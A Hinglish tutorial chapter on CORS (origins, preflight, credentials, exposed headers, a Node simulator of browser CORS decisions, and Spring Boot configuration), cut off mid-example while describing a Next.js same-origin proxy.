# Browser: CORS & the rendering pipeline

Next.js app `localhost:3000` pe, Spring Boot API `localhost:8080` pe, aur console mein laal line: "blocked by CORS policy". Har full-stack developer ne ye dekha hai, aur zyaadatar ne Stack Overflow se koi header copy karke "fix" kiya hai. Interview mein yahi sawaal ulta aata hai: "preflight kab hota hai?", "`*` credentials ke saath kyun nahi chalta?", "CORS CSRF se bachata hai kya?". Doosra half frontend rounds ka favourite: "browser HTML se pixels tak kaise pahunchta hai?", "`async` aur `defer` mein farak?", "layout thrashing kya hai?", "INP kya measure karta hai?". Is chapter ke do parts hain. **Part A (CORS)**: origin, same-origin policy, simple vs preflighted requests, poora preflight exchange, credentials, exposed headers, ek runnable "CORS decision" simulator, common errors aur unke asli fixes, Spring Boot config, proxy se CORS avoid karna, aur CORS vs CSRF vs `SameSite`. **Part B (rendering)**: navigation se DOM/CSSOM/render tree/layout/paint/composite tak, render-blocking resources, `async`/`defer`/`module`, preload, reflow vs repaint, layout thrashing, frame budget aur long tasks, Core Web Vitals, browser storage, aur XSS/CSP ka short version. End mein 10 traps, flashcards aur quiz.

Saare `js run` examples Node 22 pe chalaye gaye hain. Browser-only code (DOM, `fetch` to other origins, `requestAnimationFrame`) plain `js` blocks mein hai. CORS aur layout jaisi browser cheezein Node mein nahi hoti, isliye wahan **pure-function simulators** hain jo browser ka decision logic dikhate hain.

## Origin kya hai

**Origin = scheme + host + port.** Teeno same toh same origin, ek bhi alag toh cross-origin. Path, query aur fragment origin ka hissa nahi hain. JS mein `new URL(x).origin` seedha origin deta hai (browser aur Node dono mein):

```js run
const pairs = [
  ['https://shop.com/cart', 'https://shop.com/orders?id=7'],
  ['https://shop.com', 'http://shop.com'],
  ['https://shop.com', 'https://api.shop.com'],
  ['https://shop.com', 'https://shop.com:8443'],
  ['https://shop.com', 'https://shop.com:443'],
  ['http://localhost:3000', 'http://localhost:8080'],
  ['http://localhost:3000', 'http://127.0.0.1:3000'],
];
for (const [a, b] of pairs) {
  const oa = new URL(a).origin;
  const ob = new URL(b).origin;
  console.log(`${oa.padEnd(22)} vs ${ob.padEnd(23)} -> ${oa === ob ? 'same origin' : 'cross-origin'}`);
}
console.log('file: origin =', new URL('file:///home/dev/index.html').origin);
console.log('data: origin =', new URL('data:text/html,hi').origin);
```

```output
https://shop.com       vs https://shop.com        -> same origin
https://shop.com       vs http://shop.com         -> cross-origin
https://shop.com       vs https://api.shop.com    -> cross-origin
https://shop.com       vs https://shop.com:8443   -> cross-origin
https://shop.com       vs https://shop.com        -> same origin
http://localhost:3000  vs http://localhost:8080   -> cross-origin
http://localhost:3000  vs http://127.0.0.1:3000   -> cross-origin
file: origin = null
data: origin = null
```

| URL A | URL B | Result | Kyun |
|---|---|---|---|
| `https://shop.com/cart` | `https://shop.com/orders?id=7` | Same | Sirf path/query alag |
| `https://shop.com` | `http://shop.com` | Cross | Scheme alag |
| `https://shop.com` | `https://api.shop.com` | Cross | Host alag (subdomain bhi alag host hai) |
| `https://shop.com` | `https://shop.com:8443` | Cross | Port alag |
| `https://shop.com` | `https://shop.com:443` | Same | 443 https ka default port hai, URL parser use hata deta hai |
| `http://localhost:3000` | `http://localhost:8080` | Cross | Dev setup ka classic: Next.js vs Spring Boot |
| `http://localhost:3000` | `http://127.0.0.1:3000` | Cross | Host string alag hai, chahe same machine ho |

`file://` aur `data:` URLs ka origin **opaque** hota hai, jo string mein `"null"` dikhta hai. Sandboxed iframes bhi `Origin: null` bhejte hain. Isliye server config mein `null` origin ko kabhi allow mat karo: koi bhi sandboxed iframe use bhej sakta hai.

::: note
**Origin vs site** do alag cheezein hain, aur cookies `SameSite` "site" pe chalta hai. `https://app.shop.com` aur `https://api.shop.com` **cross-origin** hain par **same-site** (dono ka registrable domain `shop.com` hai). Ye farak CORS vs CSRF section mein kaam aayega.
:::

## Same-origin policy: kya rokta hai, kya nahi

**Same-origin policy (SOP)** browser ka base security rule hai: ek origin ka JS doosre origin ka data **padh** nahi sakta. Socho tum `bank.com` pe logged in ho aur ek tab mein `evil.com` khula hai. SOP na ho toh `evil.com` ka JS `fetch('https://bank.com/api/balance')` karke tumhari cookies ke saath tumhara balance padh leta.

Sabse important baat jo log galat samajhte hain: **SOP request bhejne se nahi rokta, response padhne se rokta hai.**

| Cross-origin kaam | Allowed? | Example |
|---|---|---|
| **Embed** karna | Haan | `<img src>`, `<script src>`, `<link rel=stylesheet>`, `<video>`, `<iframe>` |
| **Write/navigate** (request bhejna) | Haan, mostly | Link click, redirect, `<form method=POST>` submit |
| **Read** karna (JS se response/DOM padhna) | **Nahi**, jab tak CORS allow na kare | `fetch`/XHR ka response, cross-origin iframe ka `document`, canvas pe draw ki hui cross-origin image ke pixels |
| Storage | Origin-wise alag | `localStorage`, IndexedDB har origin ka apna |

`<script src="https://cdn.other.com/lib.js">` chal jaata hai kyunki ye "embed" hai: code tumhare page mein run hota hai, tum uska source text JS se padh nahi rahe. `<form>` cross-origin POST kar sakta hai kyunki web 1995 se aise hi chal raha hai; yahi CSRF ka root cause hai.

## CORS: browser ka controlled exception

Modern apps ko cross-origin reads chahiye: SPA `app.shop.com` pe, API `api.shop.com` pe. **CORS (Cross-Origin Resource Sharing)** woh protocol hai jisme **server headers se bolta hai** "is origin ko mera response padhne do", aur **browser** us permission ko enforce karta hai.

```mermaid
sequenceDiagram
    participant JS as "JS on app.shop.com"
    participant B as Browser
    participant S as "api.shop.com"
    JS->>B: "fetch('https://api.shop.com/products')"
    B->>S: "GET /products + Origin: https://app.shop.com"
    S-->>B: "200 + Access-Control-Allow-Origin: https://app.shop.com"
    B-->>JS: "origin matches, response handed to JS"
```

Teen baatein jo interview mein clear honi chahiye:

1. **CORS browser enforce karta hai, server nahi.** Server sirf headers bhejta hai. `curl`, Postman, ek Java `RestClient`, ya doosra backend CORS ko ignore karte hain, kyunki unke paas protect karne ke liye koi user ka logged-in browser session nahi hai. "Postman mein chal raha hai, browser mein nahi" ka matlab hai: CORS headers missing ya galat hain.
2. **CORS server ki security nahi hai.** Ye SOP ko *dheela* karta hai, tight nahi. Tumhare API ko authentication aur authorization chahiye hi; CORS attacker ko `curl` se call karne se nahi rokta.
3. **Block hone pe bhi request aksar server tak pahunch chuki hoti hai.** Simple request ke case mein server ne kaam kar diya, response bhej diya, aur browser ne bas JS ko response dene se mana kar diya. JS ko sirf ek generic error milta hai (`fetch` reject hota hai `TypeError` ke saath, Chrome mein "Failed to fetch"); network error aur CORS error mein JS farak nahi kar sakta. Asli wajah sirf DevTools console mein dikhti hai.

## Simple requests vs preflighted requests

Har cross-origin request seedhi nahi jaati. Browser request ko do categories mein baantta hai.

**Simple request** (spec ki bhaasha mein: jo preflight trigger nahi karti) woh hai jo ek plain HTML `<form>` bhi bhej sakta tha. Saari conditions true honi chahiye:

- Method `GET`, `HEAD` ya `POST`.
- Sirf **CORS-safelisted request headers**: `Accept`, `Accept-Language`, `Content-Language`, `Content-Type`, aur ek simple `Range` (`bytes=100-` jaisa). Values ki bhi kuch limits hain (length, kuch bytes allowed nahi). Browser khud jo headers lagata hai (`User-Agent`, `Origin`, `Cookie`...) count nahi hote.
- `Content-Type` sirf `application/x-www-form-urlencoded`, `multipart/form-data` ya `text/plain` (parameters jaise `;charset=UTF-8` chalte hain).
- Body `ReadableStream` na ho, aur XHR ke `upload` pe event listener na ho.

Inme se kuch bhi toota, toh browser pehle ek **preflight** (`OPTIONS` request) bhej ke server se permission maangta hai, aur asli request tabhi bhejta hai jab preflight pass ho. Logic: purane servers ko kabhi aisi cross-origin requests mili hi nahi thi jo form nahi bhej sakta (jaise `DELETE`, ya JSON body). Woh unke liye ready nahi the, isliye browser pehle poochhta hai.

::: warn
**`Content-Type: application/json` preflight trigger karta hai.** Har `fetch(url, { method: 'POST', body: JSON.stringify(x), headers: { 'Content-Type': 'application/json' } })` cross-origin pe do requests hai: pehle `OPTIONS`, phir `POST`. Isi tarah `Authorization: Bearer ...` header bhi preflight trigger karta hai, kyunki woh safelisted nahi hai. Matlab tumhari SPA ki lagbhag har authenticated API call preflighted hai.
:::

Ye rules ek chhote function mein:

```js run
const SAFE_METHODS = new Set(['GET', 'HEAD', 'POST']);
const SAFE_HEADERS = new Set(['accept', 'accept-language', 'content-language', 'content-type', 'range']);
const SAFE_CONTENT_TYPES = new Set(['application/x-www-form-urlencoded', 'multipart/form-data', 'text/plain']);

// Returns the reasons a request needs a preflight (empty array = simple request).
function preflightReasons({ method = 'GET', headers = {} }) {
  const reasons = [];
  if (!SAFE_METHODS.has(method.toUpperCase())) reasons.push(`method ${method}`);
  for (const [name, value] of Object.entries(headers)) {
    const h = name.toLowerCase();
    if (!SAFE_HEADERS.has(h)) reasons.push(`header ${h}`);
    else if (h === 'content-type') {
      const essence = value.split(';')[0].trim().toLowerCase();
      if (!SAFE_CONTENT_TYPES.has(essence)) reasons.push(`content-type ${essence}`);
    } else if (h === 'range' && !/^bytes=\d+-\d*$/.test(value)) reasons.push('non-simple range');
  }
  return reasons;
}

const requests = [
  ['GET /products', { method: 'GET' }],
  ['POST form', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' } }],
  ['POST text/plain', { method: 'POST', headers: { 'Content-Type': 'text/plain;charset=UTF-8' } }],
  ['POST JSON', { method: 'POST', headers: { 'Content-Type': 'application/json' } }],
  ['GET + bearer token', { method: 'GET', headers: { Authorization: 'Bearer eyJ...' } }],
  ['DELETE /orders/7', { method: 'DELETE' }],
  ['GET + X-Request-Id', { method: 'GET', headers: { 'X-Request-Id': 'r-42' } }],
  ['GET + Range', { method: 'GET', headers: { Range: 'bytes=0-1023' } }],
];
for (const [label, req] of requests) {
  const r = preflightReasons(req);
  console.log(`${label.padEnd(20)} ${r.length ? 'PREFLIGHT (' + r.join(', ') + ')' : 'simple'}`);
}
```

```output
GET /products        simple
POST form            simple
POST text/plain      simple
POST JSON            PREFLIGHT (content-type application/json)
GET + bearer token   PREFLIGHT (header authorization)
DELETE /orders/7     PREFLIGHT (method DELETE)
GET + X-Request-Id   PREFLIGHT (header x-request-id)
GET + Range          simple
```

`text/plain` wala trick dekho: kuch log preflight bachane ke liye JSON ko `text/plain` bana ke bhejte hain. Kaam karta hai, par server ko content-type pe bharosa band karna padta hai, aur ye wahi request hai jo ek CSRF form bhi bhej sakta hai. Preflight ka cost kam karna ho toh `Access-Control-Max-Age` se cache karo (agla section) ya same-origin proxy lagao.

## Preflight exchange, line by line

SPA `https://app.shop.com` se ye call karti hai:

```js
const res = await fetch('https://api.shop.com/orders', {
  method: 'PUT',
  credentials: 'include',
  headers: { 'Content-Type': 'application/json', 'X-Request-Id': 'r-42' },
  body: JSON.stringify({ id: 7, qty: 2 }),
});
```

**Step 1, preflight request** (browser khud banata hai, JS ka isme koi haath nahi):

```http
OPTIONS /orders HTTP/1.1
Host: api.shop.com
Origin: https://app.shop.com
Access-Control-Request-Method: PUT
Access-Control-Request-Headers: content-type,x-request-id
```

- `Origin`: kaun poochh raha hai.
- `Access-Control-Request-Method`: asli request ka method.
- `Access-Control-Request-Headers`: asli request ke **non-safelisted** headers, lowercase, sorted, comma-separated. `content-type` yahan isliye hai kyunki uski value `application/json` hai.
- Preflight mein **cookies ya `Authorization` nahi jaate**, chahe asli request `credentials: 'include'` ho. Isliye server ka auth layer agar `OPTIONS` pe bhi login maange, toh preflight hamesha fail hoga (Spring Security wala classic bug, neeche).

**Step 2, preflight response** (server):

```http
HTTP/1.1 204 No Content
Access-Control-Allow-Origin: https://app.shop.com
Access-Control-Allow-Methods: GET, POST, PUT, DELETE
Access-Control-Allow-Headers: Content-Type, X-Request-Id
Access-Control-Allow-Credentials: true
Access-Control-Max-Age: 3600
Vary: Origin, Access-Control-Request-Method, Access-Control-Request-Headers
```

Browser check karta hai:

| Check | Pass condition |
|---|---|
| Status | 2xx (`200` ya `204`). `401`, `403`, `404`, ya redirect (`301/302`) = fail |
| `Access-Control-Allow-Origin` | Exactly `https://app.shop.com`, ya `*` (sirf bina credentials) |
| `Access-Control-Allow-Credentials` | `true`, kyunki request `credentials: 'include'` hai |
| `Access-Control-Allow-Methods` | `PUT` list mein ho (`GET/HEAD/POST` hamesha allowed maane jaate hain) |
| `Access-Control-Allow-Headers` | `content-type` aur `x-request-id` dono list mein (case-insensitive) |

`Access-Control-Max-Age: 3600` bolta hai "is permission ko ek ghante tak cache karo", taaki har call pe preflight na ho. Header na ho toh default sirf 5 seconds hai. Browsers apna cap lagate hain: Chromium 2 ghante (7200 s), Firefox 24 ghante. Cache (origin, URL, method/header) ke hisaab se hota hai, toh har naya URL (jaise `/orders/7`, `/orders/8`) apna alag preflight karta hai.

`Methods` aur `Headers` mein `*` wildcard bhi chalta hai, par **sirf bina credentials wali request pe**, aur `Authorization` header `*` mein cover nahi hota: use naam se list karna padta hai.

**Step 3, asli request** (preflight pass hone ke baad hi):

```http
PUT /orders HTTP/1.1
Host: api.shop.com
Origin: https://app.shop.com
Cookie: SESSION=abc123
Content-Type: application/json
X-Request-Id: r-42

{"id":7,"qty":2}
```

**Step 4, asli response**: isme bhi CORS headers **dobara** chahiye. Preflight pass hona kaafi nahi; browser asli response pe bhi origin aur credentials check karta hai.

```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://app.shop.com
Access-Control-Allow-Credentials: true
Access-Control-Expose-Headers: X-Request-Id
Vary: Origin
Content-Type: application/json

{"id":7,"qty":2,"status":"UPDATED"}
```

```mermaid
sequenceDiagram
    participant B as "Browser (app.shop.com)"
    participant S as "api.shop.com"
    B->>S: "OPTIONS /orders (Origin, ACR-Method: PUT, ACR-Headers)"
    S-->>B: "204 + Allow-Origin, Allow-Methods, Allow-Headers, Max-Age"
    Note over B: "checks pass, preflight cached for Max-Age"
    B->>S: "PUT /orders + Cookie + JSON body"
    S-->>B: "200 + Allow-Origin + Allow-Credentials"
    Note over B: "checks pass again, JS gets the response"
```

## Credentials: cookies ke saath CORS

`fetch` default mein cross-origin requests pe **cookies nahi bhejta**. `credentials` option teen values leta hai:

| `credentials` | Cookies / HTTP auth bhejega? | Response ke `Set-Cookie` store honge? |
|---|---|---|
| `'omit'` | Kabhi nahi | Nahi |
| `'same-origin'` (default) | Sirf same-origin requests pe | Sirf same-origin |
| `'include'` | Cross-origin pe bhi | Haan |

XHR (aur axios) mein equivalent `withCredentials = true` hai. `credentials: 'include'` ke saath server pe teen rules:

1. `Access-Control-Allow-Origin` **exact origin** hona chahiye. `*` allowed nahi. Logic: `*` ka matlab "public data, koi bhi padhe". Cookies ke saath response user-specific hai, toh "koi bhi padhe" ka matlab hoga koi bhi site tumhare user ka data padh le.
2. `Access-Control-Allow-Credentials: true` hona chahiye, preflight aur asli response dono pe.
3. Methods/headers ke wildcard `*` bhi credentials ke saath literal string maane jaate hain, wildcard nahi.

Multiple origins allow karne hain toh server request ka `Origin` ek **allow-list** se match karke wahi origin wapas bhejta hai. Header mein ek hi origin aa sakta hai; `Access-Control-Allow-Origin: https://a.com, https://b.com` invalid hai.

::: warn
**Origin reflect karna** (`Access-Control-Allow-Origin: <jo bhi request mein aaya>` + `Allow-Credentials: true`) `*` + credentials ka chhupa hua version hai, aur real-world mein common vulnerability hai: koi bhi site tumhare logged-in user ka data padh sakti hai. Hamesha allow-list se match karo. Regex se match kar rahe ho toh anchor lagao: `shop\.com` wala unanchored regex `evilshop.com` aur `shop.com.evil.net` dono ko pass kar dega.
:::

### `Vary: Origin` kyun

Jab `Access-Control-Allow-Origin` request ke origin pe depend karta hai, toh response ke saath `Vary: Origin` bhejo. Warna beech ka cache (CDN, reverse proxy, browser HTTP cache) `app.shop.com` ke liye bana response (`Allow-Origin: https://app.shop.com`) `admin.shop.com` ko serve kar dega, aur admin ke liye CORS randomly fail hoga. Ye bug sirf production mein CDN ke peeche dikhta hai, local pe kabhi nahi. CDN caching detail [HLD CDN chapter](#/topic/hld-06) mein.

### Cookies aur third-party cookie restrictions

CORS pass hona cookie bhejne ki guarantee nahi hai. Cookie apne rules se chalti hai (`SameSite`, `Secure`, `Domain`), aur browsers ki **third-party cookie** policies alag layer hain. `app.shop.com` se `api.shop.com` same-site hai, toh koi problem nahi. Par `app.shop.com` se `api.shop-payments.io` cross-site hai: cookie ko `SameSite=None; Secure` chahiye, aur Safari aur Firefox default mein aisi third-party cookies block ya partition karte hain. Chrome ne default blocking ka plan 2024–25 mein chhod diya, par users khud block kar sakte hain. Practical rule: **design aisa karo ki auth cross-site cookies pe depend na kare**. API ko same-site subdomain pe rakho, ya same-origin proxy lagao (neeche).

## Response headers padhna: `Access-Control-Expose-Headers`

CORS pass hone ke baad bhi JS ko response ke **saare headers nahi milte**. By default sirf **CORS-safelisted response headers** readable hain: `Cache-Control`, `Content-Language`, `Content-Length`, `Content-Type`, `Expires`, `Last-Modified`, `Pragma`. Baaki sab (`X-Total-Count`, `ETag`, `Location`, `X-Request-Id`, `Content-Disposition`) ke liye server ko bolna padta hai:

```http
Access-Control-Expose-Headers: X-Total-Count, ETag, Content-Disposition
```

Pagination ka classic bug: backend `X-Total-Count` bhejta hai, Network tab mein dikh raha hai, par `res.headers.get('X-Total-Count')` `null` deta hai. Network tab browser ka view hai, `headers.get` JS ka view hai. `Set-Cookie` kabhi bhi JS ko nahi milta, expose karke bhi nahi.

## CORS decision simulator

Ab saare rules ek jagah. Ye pure function browser ka decision simulate karta hai: request + server config do, aur ye batata hai preflight hua ya nahi, request server tak pahunchi ya nahi, aur JS response padh payega ya nahi. Server ka model sabse minimal common behaviour hai: origin allow-list mein ho toh CORS headers lagata hai, warna sirf headers nahi lagata aur request phir bhi process karta hai.

```js run
const SAFE_METHODS = new Set(['GET', 'HEAD', 'POST']);
const SAFE_REQ_HEADERS = new Set(['accept', 'accept-language', 'content-language', 'content-type']);
const SAFE_TYPES = new Set(['application/x-www-form-urlencoded', 'multipart/form-data', 'text/plain']);
const SAFE_RES_HEADERS = ['cache-control', 'content-language', 'content-length', 'content-type', 'expires', 'last-modified', 'pragma'];

function nonSafelistedHeaders(headers) {
  return Object.entries(headers)
    .filter(([n, v]) => !SAFE_REQ_HEADERS.has(n.toLowerCase())
      || (n.toLowerCase() === 'content-type' && !SAFE_TYPES.has(v.split(';')[0].trim().toLowerCase())))
    .map(([n]) => n.toLowerCase());
}

// What a typical server CORS layer sends back.
function serverCorsHeaders(cfg, origin, isPreflight) {
  const allowed = cfg.origins === '*' || cfg.origins.includes(origin);
  if (!allowed) return {};
  const h = { 'access-control-allow-origin': cfg.origins === '*' ? '*' : origin };
  if (cfg.credentials) h['access-control-allow-credentials'] = 'true';
  if (isPreflight) {
    h['access-control-allow-methods'] = (cfg.methods || []).join(', ');
    h['access-control-allow-headers'] = (cfg.headers || []).join(', ');
  } else if (cfg.expose) {
    h['access-control-expose-headers'] = cfg.expose.join(', ');
  }
  return h;
}

// The browser's CORS check, shared by the preflight and the actual response.
function corsCheck(res, req) {
  const acao = res['access-control-allow-origin'];
  if (!acao) return "no 'Access-Control-Allow-Origin' header";
  if (req.credentials && acao === '*') return "wildcard '*' not allowed when credentials mode is 'include'";
  if (acao !== '*' && acao !== req.origin) return `Allow-Origin '${acao}' does not match '${req.origin}'`;
  if (req.credentials && res['access-control-allow-credentials'] !== 'true') return "'Access-Control-Allow-Credentials' is not 'true'";
  return null;
}

const list = s => (s || '').split(',').map(x => x.trim().toLowerCase()).filter(Boolean);

function simulate(req, server) {
  const out = [];
  const extra = nonSafelistedHeaders(req.headers || {});
  const needsPreflight = !SAFE_METHODS.has(req.method) || extra.length > 0;
  if (needsPreflight) {
    out.push(`preflight OPTIONS (${[!SAFE_METHODS.has(req.method) ? req.method : null, ...extra].filter(Boolean).join(', ')})`);
    const status = server.optionsStatus || 204;
    const res = status < 300 ? serverCorsHeaders(server.cors, req.origin, true) : {};
    let why = status >= 300 ? `preflight got HTTP ${status}` : corsCheck(res, req);
    if (!why) {
      const methods = list(res['access-control-allow-methods']);
      const headers = list(res['access-control-allow-headers']);
      const wild = !req.credentials;
      if (!SAFE_METHODS.has(req.method) && !methods.includes(req.method.toLowerCase()) && !(wild && methods.includes('*'))) {
        why = `method ${req.method} not in Access-Control-Allow-Methods`;
      }
      const missing = extra.find(h => !headers.includes(h) && !(wild && headers.includes('*') && h !== 'authorization'));
      if (!why && missing) why = `header '${missing}' not in Access-Control-Allow-Headers`;
    }
    if (why) return [...out, `BLOCKED at preflight: ${why}`, 'actual request was never sent'];
    out.push('preflight passed');
  } else {
    out.push('simple request, no preflight');
  }
  out.push(`server executed ${req.method} ${req.path}${req.credentials ? ' (with cookies)' : ''}`);
  const res = serverCorsHeaders(server.cors, req.origin, false);
  const why = corsCheck(res, req);
  if (why) return [...out, `BLOCKED on response: ${why}`, 'JS sees: TypeError (Failed to fetch)'];
  const readable = [...SAFE_RES_HEADERS, ...list(res['access-control-expose-headers'])];
  const shown = ['content-type', 'x-total-count'].map(h => `${h}=${readable.includes(h) ? 'readable' : 'null'}`);
  return [...out, `ALLOWED, JS reads the body; headers: ${shown.join(', ')}`];
}

const APP = 'https://app.shop.com';
const strict = { origins: [APP], methods: ['GET', 'POST', 'PUT', 'DELETE'], headers: ['Content-Type'] };
const scenarios = [
  ['1. public GET, server allows *',
    { origin: APP, method: 'GET', path: '/products' }, { cors: { origins: '*' } }],
  ['2. POST JSON, origin allow-listed',
    { origin: APP, method: 'POST', path: '/orders', headers: { 'Content-Type': 'application/json' } }, { cors: strict }],
  ['3. POST JSON + bearer token, Authorization not allowed',
    { origin: APP, method: 'POST', path: '/orders', headers: { 'Content-Type': 'application/json', Authorization: 'Bearer t' } }, { cors: strict }],
  ['4. cookies + server answers *',
    { origin: APP, method: 'GET', path: '/me', credentials: true }, { cors: { origins: '*', credentials: true } }],
  ['5. cookies + exact origin + Allow-Credentials',
    { origin: APP, method: 'GET', path: '/me', credentials: true }, { cors: { origins: [APP], credentials: true } }],
  ['6. auth filter rejects OPTIONS with 401',
    { origin: APP, method: 'DELETE', path: '/orders/7' }, { cors: strict, optionsStatus: 401 }],
  ['7. form POST from an origin NOT in the list',
    { origin: 'https://evil.example', method: 'POST', path: '/transfer', headers: { 'Content-Type': 'application/x-www-form-urlencoded' } }, { cors: strict }],
  ['8. GET with X-Total-Count exposed',
    { origin: APP, method: 'GET', path: '/orders?page=2' }, { cors: { ...strict, expose: ['X-Total-Count'] } }],
];
for (const [title, req, server] of scenarios) {
  console.log(title);
  for (const line of simulate(req, server)) console.log('   ' + line);
}
```

```output
1. public GET, server allows *
   simple request, no preflight
   server executed GET /products
   ALLOWED, JS reads the body; headers: content-type=readable, x-total-count=null
2. POST JSON, origin allow-listed
   preflight OPTIONS (content-type)
   preflight passed
   server executed POST /orders
   ALLOWED, JS reads the body; headers: content-type=readable, x-total-count=null
3. POST JSON + bearer token, Authorization not allowed
   preflight OPTIONS (content-type, authorization)
   BLOCKED at preflight: header 'authorization' not in Access-Control-Allow-Headers
   actual request was never sent
4. cookies + server answers *
   simple request, no preflight
   server executed GET /me (with cookies)
   BLOCKED on response: wildcard '*' not allowed when credentials mode is 'include'
   JS sees: TypeError (Failed to fetch)
5. cookies + exact origin + Allow-Credentials
   simple request, no preflight
   server executed GET /me (with cookies)
   ALLOWED, JS reads the body; headers: content-type=readable, x-total-count=null
6. auth filter rejects OPTIONS with 401
   preflight OPTIONS (DELETE)
   BLOCKED at preflight: preflight got HTTP 401
   actual request was never sent
7. form POST from an origin NOT in the list
   simple request, no preflight
   server executed POST /transfer
   BLOCKED on response: no 'Access-Control-Allow-Origin' header
   JS sees: TypeError (Failed to fetch)
8. GET with X-Total-Count exposed
   simple request, no preflight
   server executed GET /orders?page=2
   ALLOWED, JS reads the body; headers: content-type=readable, x-total-count=readable
```

Har scenario ka sabak:

- **1 aur 8**: dono allowed, par sirf 8 mein `X-Total-Count` readable hai, kyunki wahan expose kiya. 2 mein JSON ki wajah se preflight hua aur pass hua.
- **3**: preflight pe hi ruk gaya; `POST` kabhi server tak nahi gaya. Fix: server ki `Allow-Headers` list mein `Authorization` jodo.
- **4**: sabse khatarnaak lesson. Request **server tak gayi, cookies ke saath, aur server ne kaam kar diya**. Browser ne sirf response JS se chhupa liya. Agar ye `GET` state badalta (jo nahi karna chahiye), toh damage ho chuka hota.
- **6**: preflight 401 se fail. Spring Security wala classic bug.
- **7**: `evil.example` allow-list mein nahi tha, phir bhi **server ne `POST /transfer` execute kar diya**, kyunki form POST simple request hai aur preflight hota hi nahi. CORS ne sirf response padhne se roka. Yahi wajah hai ki **CORS CSRF protection nahi hai**. (Spring ka `DefaultCorsProcessor` isse zyada strict hai: CORS-configured path pe disallowed `Origin` wali request ko seedha 403 "Invalid CORS request" de deta hai. Ye framework ka server-side `Origin` check hai, CORS protocol ki guarantee nahi; CSRF ke liye iske bharose mat raho.)

## Common CORS errors aur unke asli fixes

Chrome console ke messages kuch is tarah ke hote hain (exact wording browser aur version ke saath badalta hai):

| Console message (approx) | Asli wajah | Sahi fix |
|---|---|---|
| "No 'Access-Control-Allow-Origin' header is present on the requested resource" | Server pe CORS config hi nahi; **ya** response error wala hai (500, 401, 404) aur woh error path CORS headers nahi lagata | CORS config add karo. Error responses (exception handler, gateway, nginx) pe bhi headers aane chahiye, warna asli 500 bhi "CORS error" dikhega |
| "Response to preflight request doesn't pass access control check: It does not have HTTP ok status" | `OPTIONS` pe 401/403/404/405. Auth filter ya routing `OPTIONS` handle nahi karta | CORS handling auth se **pehle** (Spring Security mein `http.cors(...)`), `OPTIONS` ko 2xx do |
| "The value of the 'Access-Control-Allow-Origin' header ... must not be the wildcard '*' when the request's credentials mode is 'include'" | Cookies bhej rahe ho, server `*` bolta hai | Exact origin allow-list + `Allow-Credentials: true` |
| "Request header field authorization is not allowed by Access-Control-Allow-Headers in preflight response" | Header list mein nahi | `Allow-Headers` mein jodo (`Authorization` `*` mein cover nahi hota) |
| "The 'Access-Control-Allow-Origin' header contains multiple values" | Header do jagah lag raha hai: nginx/gateway **aur** app dono | CORS sirf ek layer mein karo |
| "Redirect is not allowed for a preflight request" | `OPTIONS` ko redirect mila: http→https, trailing slash `/orders` → `/orders/`, ya login page | Frontend mein exact final URL use karo; redirect hata do |
| Origin mismatch, jabki config "sahi" lagta hai | Config mein `https://app.shop.com/` (trailing slash), `http` vs `https`, ya port missing | Origin = scheme + host + port, bina path ke, character by character match |

**Galat "fixes"** jo interview mein red flag hain: browser ko `--disable-web-security` ke saath chalana, "CORS unblock" extension, `mode: 'no-cors'` lagana (agla-se-agla section), ya production server pe origin reflect karna. Ye sab problem chhupate hain, solve nahi karte.

## Spring Boot mein CORS fix karna

Teen levels hain, chhote se bade scope tak. Detail aur Security filter order [Spring Security chapter](#/topic/spring-11) mein hai; yahan short version.

**1. Per controller/method: `@CrossOrigin`**

```java nocheck
@RestController
@RequestMapping("/api/products")
@CrossOrigin(origins = "https://app.shop.com", maxAge = 3600)
class ProductController {
    @GetMapping
    List<Product> all() { return service.findAll(); }
}
```

Quick hai, par har controller pe copy-paste hota hai aur config bikhar jaata hai.

**2. Global, Spring MVC level: `WebMvcConfigurer`**

```java nocheck
@Configuration
class WebConfig implements WebMvcConfigurer {
    @Override
    public void addCorsMappings(CorsRegistry registry) {
        registry.addMapping("/api/**")
                .allowedOrigins("https://app.shop.com", "https://admin.shop.com")
                .allowedMethods("GET", "POST", "PUT", "DELETE")
                .allowedHeaders("Content-Type", "Authorization", "X-Request-Id")
                .exposedHeaders("X-Total-Count")
                .allowCredentials(true)
                .maxAge(3600);
    }
}
```

**3. Spring Security ho toh: `CorsConfigurationSource` + `http.cors(...)`**

MVC level ka CORS `DispatcherServlet` ke andar chalta hai, aur Spring Security ka filter chain usse **pehle**. Preflight mein `Authorization` header nahi hota, toh Security use 401 dekar wapas bhej deta hai, aur MVC ka CORS config tak baat pahunchti hi nahi (simulator ka scenario 6). Fix: CORS ko Security chain mein enable karo, taaki `CorsFilter` authentication se pehle preflight ka jawab de:

```java nocheck
@Bean
SecurityFilterChain api(HttpSecurity http) throws Exception {
    http.cors(Customizer.withDefaults())          // picks up the CorsConfigurationSource bean below
        .authorizeHttpRequests(a -> a.anyRequest().authenticated())
        .oauth2ResourceServer(o -> o.jwt(Customizer.withDefaults()));
    return http.build();
}

@Bean
CorsConfigurationSource corsConfigurationSource() {
    CorsConfiguration cfg = new CorsConfiguration();
    cfg.setAllowedOriginPatterns(List.of("https://*.shop.com"));   // patterns work with credentials, "*" does not
    cfg.setAllowedMethods(List.of("GET", "POST", "PUT", "DELETE"));
    cfg.setAllowedHeaders(List.of("Content-Type", "Authorization", "X-Request-Id"));
    cfg.setExposedHeaders(List.of("X-Total-Count"));
    cfg.setAllowCredentials(true);
    cfg.setMaxAge(3600L);
    UrlBasedCorsConfigurationSource source = new UrlBasedCorsConfigurationSource();
    source.registerCorsConfiguration("/api/**", cfg);
    return source;
}
```

- `setAllowedOrigins(List.of("*"))` + `setAllowCredentials(true)` pe Spring startup/request pe error deta hai. Subdomains chahiye toh `setAllowedOriginPatterns`; Spring match hone pe exact origin wapas bhejta hai, `*` nahi.
- Spring ka CORS processor `Vary: Origin, Access-Control-Request-Method, Access-Control-Request-Headers` khud lagata hai.
- Gateway (Spring Cloud Gateway, nginx, API Gateway) hai toh CORS **wahan ya app mein, ek hi jagah** karo; dono jagah hua toh "multiple values" error.

## CORS se bacho: same-origin proxy

Sabse simple CORS fix: **cross-origin request hi mat karo.** Browser ko lagna chahiye ki woh apne hi origin se baat kar raha hai, aur server-side koi proxy request ko asli API tak pahuncha de. Server-to-server call pe CORS lagta hi nahi.

**Next.js rewrites** (`next.config.js`): browser `/api/orders` call karta hai (same origin), Next.js server use `https://api.shop.com/orders` pe forward karta hai.

```js
// next.config.js
module.exports = {
  async rewrites() {
